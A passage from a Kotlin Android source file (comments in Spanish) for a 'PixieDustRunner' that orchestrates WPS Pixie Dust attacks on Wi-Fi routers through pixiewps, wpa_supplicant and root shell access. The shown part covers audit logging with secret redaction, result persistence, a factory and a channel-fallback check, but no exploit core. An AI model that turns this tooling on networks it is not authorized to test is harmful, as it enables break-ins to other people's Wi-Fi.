            setting = setting.takeIf { it.exitCode == 0 }
                ?.let { WifiRestore.parseWifiOnSetting(it.output) }
        )
    }

    private fun log(message: String) {
        // Mantener el flujo detallado en memoria para la sesión y el informe,
        // pero no volcar secretos WPS/M3 ni tramas crudas al logcat del sistema.
        Log.d(TAG, redactSensitiveSystemLogLine(message))
        auditEvents.add(message)
        onLog(message)
    }

    /** Registra un hito de tiempo para la sección «Resumen» del log. */
    private fun markTiming(label: String) {
        auditTimings += PixieAuditLog.AuditTiming(label, System.nanoTime())
    }

    /** Notifica un hito de progreso a la UI; nunca debe romper la auditoría. */
    private fun stage(value: PixieDustStage) {
        try {
            onStage(value)
        } catch (e: Exception) {
            ShellExecutor.logW(TAG, "Stage callback failed: $value (${e.message})")
        }
    }

    /**
     * Guarda el log de auditoría con el estado actual. Se usa tanto en las
     * salidas tempranas como en el `finally` de [runAttack] para que ningún
     * camino pierda el registro.
     */
    private fun persistAuditLog(
        result: PixieDustResult?,
        target: PixieAuditLog.Target,
        rawOutput: StringBuilder
    ) {
        // Toda salida pasa por aquí, incluidas las tempranas: la auditoría
        // deja de estar "en vuelo" y los onCreate vuelven a poder aplicar la
        // restauración pendiente de una auditoría anterior.
        attackRestore.markAttackFinished()
        try {
            // El hito final se marca aquí: este método es el único punto por
            // el que pasan todas las salidas, incluidas las tempranas.
            markTiming(AuditTimingLabels.END)
            // `Collections.synchronizedList` exige sincronizar la iteración:
            // el hilo lector del supplicant aún podría estar añadiendo líneas
            // (y cleanup, marcando hitos desde el hilo de cancelación).
            val events = synchronized(auditEvents) { auditEvents.toList() }
                .filterNot {
                    it.startsWith("[supplicant]") ||
                        it.startsWith("[pixiewps-stderr]")
                }
            val timings = synchronized(auditTimings) { auditTimings.toList() }
            auditLog.persist(
                result = result,
                target = target,
                eventLines = events,
                rawLines = rawOutput.toString().lines(),
                summary = PixieAuditLog.Summary(
                    timings = timings,
                    roundsUsed = attackRoundsUsed,
                    maxRounds = MAX_ATTACK_ROUNDS,
                    directedScan = target.freqMHz != null,
                    fullBandFallbackUsed = attackFullBandFallback,
                    pixiewpsMode = attackPixiewpsMode
                ),
                log = ::log
            )
        } catch (e: Exception) {
            ShellExecutor.logE(TAG, "Error saving audit log", e)
        }
    }

    // ========================================================================
    // Clases de soporte internas
    // ========================================================================

    private data class M3Attempt(
        val data: M3Parser.M3Data?,
        val failureReason: String?,
        val m5m7: M3Parser.M5M7Capture?,
        /** true si el AP terminó la negociación y no tiene sentido reintentar. */
        val terminal: Boolean = false,
        /** true si esta ronda pide gastar el único reintento full-band de runAttack. */
        val fullBandFallback: Boolean = false,
        /** Código WPS `config_error` que reportó el AP al abortar, si lo hubo. */
        val configError: Int? = null
    )

    companion object {
        private const val TAG = "PixieDustRunner"

        /**
         * Crea el runner con las dependencias reales (producción).
         * Los tests construyen [PixieDustRunner] directamente con fakes.
         */
        internal fun create(
            context: Context,
            ioDispatcher: CoroutineDispatcher = Dispatchers.IO,
            onLog: (String) -> Unit = {},
            onStage: (PixieDustStage) -> Unit = {}
        ): PixieDustRunner {
            // `context` llega con el locale persistido de la app (ver
            // PixieDustViewModel); el applicationContext no lo reflejaría.
            val appContext = context.applicationContext
            val supplicant = SupplicantProcesses(appContext)
            return PixieDustRunner(
                ioDispatcher = ioDispatcher,
                onLog = onLog,
                onStage = onStage,
                supplicant = supplicant,
                pixiewps = PixiewpsExecutor(appContext),
                pskExtractor = PixiePskExtractor(appContext, supplicant),
                nativeBinaries = SystemNativeBinaries(context),
                auditLog = SystemAuditLog(appContext),
                attackRestore = SystemAttackRestore(appContext),
                strings = { id, args -> context.getString(id, *args) },
                shellExec = { cmd, timeout -> PixieProcessSupport.execSu(cmd, timeout) },
                isWifiEnabled = {
                    (appContext.getSystemService(Context.WIFI_SERVICE) as? WifiManager)
                        ?.isWifiEnabled
                }
            )
        }
    }
}

/**
 * Decide si conviene gastar el único reintento full-band del ataque: el AP no
 * apareció en ningún escaneo o selección de BSS del supplicant.
 *
 * [fallbackAvailable] significa que esta ronda escaneó restringida al canal
 * del objetivo (`freq_list`) y que el reintento aún no se consumió. Cubre el
 * caso raro en que el router cambia de canal entre el escaneo de la UI y la
 * auditoría (auto-channel tras un reinicio): sin este reintento, la auditoría
 * reportaría "fuera de alcance" aunque el AP siguiera en alcance, solo que en
 * otro canal.
 */
internal fun shouldFallbackToFullBandScan(
    bssidSeen: Boolean,
    fallbackAvailable: Boolean
): Boolean = !bssidSeen && fallbackAvailable
